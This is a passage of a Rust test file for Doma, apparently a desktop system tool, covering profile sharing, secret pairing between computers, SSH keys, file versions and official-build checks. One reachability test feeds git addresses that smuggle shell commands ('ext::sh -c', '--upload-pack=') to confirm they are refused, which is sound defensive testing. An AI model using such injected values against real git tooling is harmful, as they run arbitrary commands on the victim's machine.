    let mut request = ShareRequest {
        form: "git".into(),
        ..ShareRequest::default()
    };
    let (_, ready) = share::review(me.here(), &request, None).unwrap();
    assert_eq!(
        ready.hand_over(me.here(), &Quiet).unwrap_err().code,
        "no-repository"
    );

    request.target = Some(public.display().to_string());
    request.leave_out = vec!["assets/harbor.jpg".into()];
    let (shown, ready) = share::review(me.here(), &request, None).unwrap();
    let result = ready.hand_over(me.here(), &Quiet).unwrap();
    let version = result["version"].as_str().unwrap();
    assert_eq!(git(&public, &["rev-parse", "main"]), version);
    let opened = me.open(&public);
    assert_eq!(id(&opened.snapshot), shown.snapshot);
    assert_eq!(opened.revision.as_deref(), Some(version));

    // Never into the private one, whatever it is called here.
    git(
        &me.places.profile,
        &["init", "--quiet", "--initial-branch=main"],
    );
    commit(&me.places.profile);
    let private = me.at("private.git");
    git(
        &me.places.profile,
        &["clone", "--quiet", "--bare", ".", private.to_str().unwrap()],
    );
    request.target = Some(private.display().to_string());
    let (_, ready) = share::review(me.here(), &request, None).unwrap();
    assert_eq!(
        ready.hand_over(me.here(), &Quiet).unwrap_err().code,
        "refused"
    );
}

#[test]
fn letting_a_computer_in_needs_the_code_on_its_screen() {
    let desktop = mine();
    let laptop = mine();
    assert_eq!(
        secrets::access(desktop.here()).unwrap(),
        doma_bus::types::Access::NotSetUp
    );
    assert_eq!(
        secrets::set_secret(desktop.here(), "wifi-home", b"x")
            .unwrap_err()
            .code,
        "refused"
    );
    let recovery = doma_secrets::RecoveryKey::generate();
    let words = recovery.words();
    secrets::set_recovery_key(desktop.here(), words.as_bytes()).unwrap();
    assert!(secrets::set_secret(desktop.here(), "wifi-home", b"correct horse").unwrap());
    assert!(secrets::set_secret(desktop.here(), "wifi-home", b"").is_err());

    // What push and Get changes do.
    let carry = |from: &Computer, to: &Computer| {
        for (path, content) in everything(&from.places.profile.join("secrets")) {
            let path = path.strip_prefix(&from.places.profile).unwrap();
            write(to.places.profile.join(path), content);
        }
    };
    carry(&desktop, &laptop);
    let here = Here {
        computer: "laptop",
        ..laptop.here()
    };
    assert!(secrets::ask_if_new(here).unwrap());
    assert!(!secrets::ask_if_new(here).unwrap(), "asks once");
    let doma_bus::types::Access::Asking { code } = secrets::access(here).unwrap() else {
        panic!("it asks");
    };
    carry(&laptop, &desktop);
    let asking = secrets::asking(desktop.here()).unwrap();
    assert_eq!(
        (asking[0].computer.as_str(), &asking[0].code),
        ("laptop", &code)
    );
    let wrong = secrets::allow(desktop.here(), "laptop", "0000 0000 0000").unwrap_err();
    assert_eq!(wrong.code, "changed");
    assert_eq!(
        secrets::allow(desktop.here(), "phone", &code)
            .unwrap_err()
            .code,
        "not-found"
    );
    secrets::allow(desktop.here(), "laptop", &code).unwrap();
    carry(&desktop, &laptop);
    assert_eq!(
        secrets::access(here).unwrap(),
        doma_bus::types::Access::Allowed
    );

    // Gone again. What it could read is remembered until the owner has replaced it.
    let gone = [doma_profile::Change::RemoveComputer {
        computer: "laptop".into(),
    }];
    assert!(secrets::state(desktop.here()).unwrap().exposed.is_empty());
    secrets::follow(desktop.here(), desktop.here().setup, &gone).unwrap();
    let exposed = secrets::state(desktop.here()).unwrap().exposed;
    assert_eq!(exposed[0].computer, "laptop");
    assert_eq!(exposed[0].secrets, ["wifi-home"]);
    secrets::replaced(&desktop.places, "laptop").unwrap();
    assert!(secrets::state(desktop.here()).unwrap().exposed.is_empty());

    // A third one has nobody to ask, but the words.
    let third = mine();
    carry(&desktop, &third);
    let here = Here {
        computer: "third",
        ..third.here()
    };
    assert_eq!(
        secrets::recover(here, b"twelve wrong words")
            .unwrap_err()
            .code,
        "refused"
    );
    secrets::recover(here, words.to_uppercase().as_bytes()).unwrap();
    assert_eq!(
        secrets::access(here).unwrap(),
        doma_bus::types::Access::Allowed
    );
}

#[test]
fn a_key_for_the_git_host() {
    let me = mine();
    assert_eq!(git_host::state(&me.places).key, None, "looking makes none");
    let key = git_host::key(me.here()).unwrap();
    assert!(
        key.public.starts_with("ssh-ed25519 ") && key.public.ends_with(" doma-desktop"),
        "{key:?}"
    );
    assert_eq!(key.path, "~/.ssh/doma_ed25519");
    assert!(key.made_by_doma && key.made.is_some());
    use std::os::unix::fs::PermissionsExt;
    let mode = |path: &str| {
        std::fs::metadata(me.home(path))
            .unwrap()
            .permissions()
            .mode()
            & 0o777
    };
    assert_eq!((mode(".ssh"), mode(".ssh/doma_ed25519")), (0o700, 0o600));
    assert_eq!(git_host::key(me.here()).unwrap(), key, "there is only one");
    assert_eq!(git_host::state(&me.places).key, Some(key.clone()));

    std::fs::copy(me.home(".ssh/doma_ed25519"), me.home(".ssh/mine")).unwrap();
    for bad in [
        "~/.ssh/none",
        "~/.ssh/doma_ed25519.pub",
        "~/.config/doma/doma.toml",
        "mine",
    ] {
        assert!(git_host::choose_key(&me.places, bad).is_err(), "{bad}");
    }
    std::fs::set_permissions(me.home(".ssh/mine"), PermissionsExt::from_mode(0o644)).unwrap();
    let open = git_host::choose_key(&me.places, "~/.ssh/mine").unwrap_err();
    assert!(open.text.contains("chmod 600"), "{open}");
    std::fs::set_permissions(me.home(".ssh/mine"), PermissionsExt::from_mode(0o600)).unwrap();
    git_host::choose_key(&me.places, "~/.ssh/mine").unwrap();
    let chosen = git_host::key(me.here()).unwrap();
    assert_eq!(
        (chosen.path.as_str(), chosen.made_by_doma),
        ("~/.ssh/mine", false)
    );
    git_host::choose_key(&me.places, "").unwrap();
    assert_eq!(git_host::key(me.here()).unwrap().path, key.path);
}

#[test]
fn a_repository_can_be_reached_or_the_reason_why_not() {
    let me = mine();
    let there = me.at("there.git");
    std::fs::create_dir_all(&there).unwrap();
    git(&there, &["init", "--quiet", "--bare"]);
    let found = git_host::check(me.here(), there.to_str().unwrap()).unwrap();
    assert!(found.reachable, "{found:?}");
    let missing = git_host::check(me.here(), me.at("missing.git").to_str().unwrap()).unwrap();
    assert!(!missing.reachable && missing.error.is_some(), "{missing:?}");
    for bad in ["ext::sh -c touch% x", "--upload-pack=touch x", ""] {
        let odd = git_host::check(me.here(), bad).unwrap();
        assert!(!odd.reachable && odd.error.is_some(), "{bad}");
    }
}

#[test]
fn a_host_that_isnt_there_is_named_and_not_blamed_on_access_rights() {
    let me = mine();
    // Without a key, nobody can be asked over SSH.
    let first = git_host::check(me.here(), "ssh://git@127.0.0.1:1/amber/profile.git").unwrap();
    let says = first.error.unwrap();
    assert!(says.contains("Copy the key"), "{says}");
    git_host::key(me.here()).unwrap();
    for (address, host) in [
        ("ssh://git@127.0.0.1:1/amber/profile.git", "127.0.0.1"),
        ("git@nowhere.invalid:amber/profile.git", "nowhere.invalid"),
        ("https://127.0.0.1:1/amber/profile.git", "127.0.0.1"),
    ] {
        let found = git_host::check(me.here(), address).unwrap();
        assert!(!found.reachable);
        assert_eq!(
            found.error.unwrap(),
            format!("{host} can't be reached. Check your network connection."),
            "{address}"
        );
    }
}

#[test]
fn an_earlier_version_comes_back_beside_the_present_one() {
    let me = mine();
    let options = doma_history::Options {
        computer: Some("desktop".into()),
        author: "Amber".into(),
        home: Some(me.places.home.clone()),
        ..doma_history::Options::default()
    };
    let repository = doma_history::Repository::open(&me.places.profile, options).unwrap();
    for text in ["first", "second"] {
        write(me.places.profile.join("home/notes.txt"), text);
        let doma = MINE.replace(
            "[storage]",
            "[files]\n\"~/notes.txt\" = { include = true }\n\n[storage]",
        );
        write(me.places.profile.join("doma.toml"), doma);
        repository.commit(text, &[]).unwrap();
    }
    write(me.home("notes.txt"), "third, not committed");
    let versions = file_versions::list(&repository, "~/notes.txt").unwrap();
    assert_eq!(versions.len(), 2, "{versions:#?}");
    assert_eq!(versions[1].size, 5);
    let first = &versions[1].version.id;
    let content = file_versions::read(me.here(), &repository, "~/notes.txt", first).unwrap();
    assert_eq!(content, b"first");
    let path = file_versions::bring_back(me.here(), &repository, "~/notes.txt", first).unwrap();
    assert!(
        path.starts_with("~/notes (") && path.ends_with(".txt"),
        "{path}"
    );
    assert_eq!(read(me.home(path.strip_prefix("~/").unwrap())), "first");
    assert_eq!(read(me.home("notes.txt")), "third, not committed");
    std::fs::remove_file(me.home("notes.txt")).unwrap();
    let path = file_versions::bring_back(me.here(), &repository, "~/notes.txt", first).unwrap();
    assert_eq!(path, "~/notes.txt");
    assert!(file_versions::bring_back(me.here(), &repository, "~/notes.txt", "HEAD").is_err());
}

#[test]
fn a_takeover_that_was_interrupted_is_taken_back_as_a_whole() {
    let mut me = mine();
    let theirs = friend(me.folder.path());
    let before = everything(&me.places.profile);
    let opened = me.open(&theirs);
    let snapshot = me.snapshot(&opened.snapshot);
    me.use_here(&snapshot, &[]).unwrap();
    assert_ne!(everything(&me.places.profile), before);
    // Killed here: nobody has said yet that it is done.
    assert!(use_here::take_back_interrupted(&me.places).unwrap());
    assert_eq!(everything(&me.places.profile), before);
    assert!(!use_here::take_back_interrupted(&me.places).unwrap());

    let mut me = mine();
    let theirs = friend(me.folder.path());
    let opened = me.open(&theirs);
    let snapshot = me.snapshot(&opened.snapshot);
    me.use_here(&snapshot, &[]).unwrap();
    use_here::is_done(&me.places);
    let after = everything(&me.places.profile);
    assert!(!use_here::take_back_interrupted(&me.places).unwrap());
    assert_eq!(everything(&me.places.profile), after);
}

/// docs/INSTALLER.md, "Making an image": whoever passes an image on redistributes what is in it.
#[test]
fn the_review_of_an_image_names_unfree_apps_and_stops_nobody() {
    use doma_updates::catalog::make::{Listings, Maker, Package};
    let me = mine();
    let mut maker = Maker::new(Listings::new()).unwrap();
    for (name, unfree) in [("firefox", false), ("gimp", true), ("steam", true)] {
        maker.add(Package {
            name: name.into(),
            unfree,
            ..Package::default()
        });
    }
    let catalog = maker.finish(&"a".repeat(40), 1).unwrap().file;
    write(me.at("build/share/doma/catalog.bin"), catalog);

    let warnings = |form: &str, mode: Option<&str>| {
        let request = ShareRequest {
            form: form.into(),
            mode: mode.map(Into::into),
            target: Some(me.at("my.iso").display().to_string()),
            ..ShareRequest::default()
        };
        let (shown, _) = share::review(me.here(), &request, None).unwrap();
        let unfree = shown.warnings.into_iter().filter(|w| w.kind == "unfree");
        unfree.map(|warning| warning.text).collect::<Vec<_>>()
    };
    let said = warnings("image", None);
    assert_eq!(said.len(), 1);
    assert!(said[0].contains("GIMP"), "{said:?}");
    assert!(said[0].contains("redistributes"), "{said:?}");
    assert!(
        !said[0].contains("Steam"),
        "it isn't in the setup: {said:?}"
    );
    // It has firmware on it and no apps. Any other share has only their names.
    let light = warnings("image", Some("lightweight"));
    assert!(light[0].contains("firmware"), "{light:?}");
    assert!(!light[0].contains("GIMP"), "{light:?}");
    assert!(warnings("bundle", None).is_empty());
}

const RELEASED: &str = "1111111111111111111111111111111111111111";
const FORK: &str = "2222222222222222222222222222222222222222";

/// The repository of Doma with its release 1.0, or a network that is down.
struct Release {
    folder: tempfile::TempDir,
    online: bool,
}

fn input(owner: &str, repo: &str, commit: &str) -> serde_json::Value {
    let hash = format!("sha256-{}=", &commit.repeat(2)[..43]);
    serde_json::json!({
        "type": "github", "owner": owner, "repo": repo, "rev": commit, "narHash": hash, "lastModified": 1,
    })
}

impl Release {
    fn new(online: bool) -> Release {
        let folder = tempfile::tempdir().unwrap();
        let lock = serde_json::json!({"version": 7, "root": "root", "nodes": {
            "root": {"inputs": {"nixpkgs": "nixpkgs"}},
            "nixpkgs": Release::packages(),
        }});
        write(folder.path().join("flake.lock"), lock.to_string());
        Release { folder, online }
    }

    fn packages() -> serde_json::Value {
        serde_json::json!({
            "locked": input("NixOS", "nixpkgs", &"3".repeat(40)),
            "original": {"type": "github", "owner": "NixOS", "repo": "nixpkgs", "ref": "nixos-26.11"},
        })
    }
}

/// The lock file of a profile that says 1.0 and names this commit of Doma.
fn lock_of(commit: &str) -> String {
    serde_json::json!({"version": 7, "root": "root", "nodes": {
        "root": {"inputs": {"doma": "doma"}},
        "doma": {
            "inputs": {"nixpkgs": "nixpkgs"},
            "locked": input("darkcodi", "doma-os", commit),
            "original": {"type": "github", "owner": "darkcodi", "repo": "doma-os", "ref": "1.0"},
        },
        "nixpkgs": Release::packages(),
    }})
    .to_string()
}

mod world {
    use super::{RELEASED, Release, input};
    use doma_updates::catalog::make::Package;
    use doma_updates::updates::world::{Commit, Entry, Latest, Pinned, Release as Version};
    use doma_updates::updates::{Error, Watch, World};
    use serde_json::Value;

    impl World for Release {
        fn branches(&self, _: &str, _: &dyn Watch) -> Result<Vec<(String, String)>, Error> {
            match self.online {
                true => Ok(vec![("refs/tags/v1.0".into(), RELEASED.into())]),
                false => Err(Error::Offline("github.com doesn't answer.".into())),
            }
        }
        fn pin(
            &self,
            _: &Value,
            _: Option<&Version>,
            commit: &str,
            _: &dyn Watch,
        ) -> Result<Pinned, Error> {
            Ok(Pinned {
                locked: input("darkcodi", "doma-os", commit),
                folder: self.folder.path().to_owned(),
            })
        }
        fn latest(&self, _: &str, _: Latest) -> Result<Vec<Entry>, Error> {
            unreachable!("nobody looks for updates")
        }
        fn newest(&self, _: &str) -> Result<Version, Error> {
            unreachable!("nobody looks for updates")
        }
        fn earlier(&self, _: &str, _: &str) -> Result<Option<Version>, Error> {
            Ok(None)
        }
        fn packages(
            &self,
            _: &Version,
            _: &mut dyn FnMut(Package),
            _: &dyn Watch,
        ) -> Result<(), Error> {
            unreachable!("nobody looks for updates")
        }
        fn commits(&self, _: Option<&str>, _: &str, _: &dyn Watch) -> Result<Vec<Commit>, Error> {
            unreachable!("nobody looks for updates")
        }
        fn file(&self, _: &str, _: &str, _: &str, _: &dyn Watch) -> Result<Option<Vec<u8>>, Error> {
            unreachable!("nobody looks for updates")
        }
    }
}

/// docs/SECURITY.md, "Sensitive settings". GitHub hands out the commits of a fork under the address of the original, so
/// the name and the address in a lock file prove nothing.
#[test]
fn a_build_is_official_only_after_somebody_has_checked_it() {
    use doma_updates::updates::Quiet as Nobody;
    let me = mine();
    let theirs = friend(me.folder.path());
    let opener = open::Opener::default();
    let source = theirs.to_str().unwrap();
    let open = || opener.open(me.here(), source, None, None).unwrap();
    let check = |snapshot: &str, world: &Release| {
        let checked = opener.check_build(me.here(), snapshot, Some(world), &Nobody);
        checked.unwrap()
    };
    let first = |opened: &doma_bus::types::Opened| {
        assert!(opened.differences[0].sensitive, "{opened:#?}");
        opened.differences[0].text.clone()
    };

    write(theirs.join("flake.lock"), lock_of(RELEASED));
    let opened = open();
    assert!(!opened.official_build);
    assert_eq!(opened.unchecked, Some(Unchecked::NotYet));
    assert!(first(&opened).contains("hasn't checked yet"));

    let offline = check(&opened.snapshot, &Release::new(false));
    assert_eq!(offline.unchecked, Some(Unchecked::CouldNot));
    assert!(!offline.official_build);
    assert_eq!(
        first(&offline),
        "Doma 1.0. Doma couldn't check whether this is an official release"
    );
    // The confirmation of another program says the same, and opening it again is a new chance.
    let snapshot = me.snapshot(&opened.snapshot);
    let described = opener.describe(me.here(), &snapshot).unwrap();
    assert_eq!(described.unchecked, Some(Unchecked::CouldNot));
    assert_eq!(open().unchecked, Some(Unchecked::NotYet));

    let official = check(&opened.snapshot, &Release::new(true));
    assert!(official.official_build);
    assert_eq!(official.unchecked, None);
    assert!(!official.differences.iter().any(|d| d.key == "build"));
    // It stays known, without a network too.
    assert!(check(&opened.snapshot, &Release::new(false)).official_build);
    assert!(open().official_build);

    write(theirs.join("flake.lock"), lock_of(FORK));
    let opened = open();
    assert_eq!(opened.unchecked, Some(Unchecked::NotYet));
    let fork = check(&opened.snapshot, &Release::new(true));
    assert!(!fork.official_build);
    assert_eq!(fork.unchecked, None);
    assert!(first(&fork).contains("not an official release"));
    // Written down, because System Properties has to know it when the build runs.
    let other = read(me.places.state.join("other-code"));
    assert_eq!(other.lines().count(), 1);
}

/// A release that this computer doesn't use comes with the versions it was made with, never with those of the author.
#[test]
fn a_release_that_isnt_here_is_asked_for() {
    let me = mine();
    let theirs = friend(me.folder.path());
    write(theirs.join("flake.lock"), lock_of(FORK));
    let source = theirs.to_str().unwrap();
    let opener = open::Opener::default();
    let open = |online: bool| {
        let world = Release::new(online);
        opener.open_with(me.here(), source, None, Some("1.0"), Some(&world))
    };
    let error = open(false).unwrap_err();
    assert!(
        error.text.contains("github.com doesn't answer"),
        "{error:?}"
    );
    let opened = open(true).unwrap();
    let lock = read(me.snapshot(&opened.snapshot).folder.join("flake.lock"));
    assert!(lock.contains(RELEASED) && !lock.contains(FORK), "{lock}");
    // It stays known.
    assert_eq!(open(false).unwrap().snapshot, opened.snapshot);
}
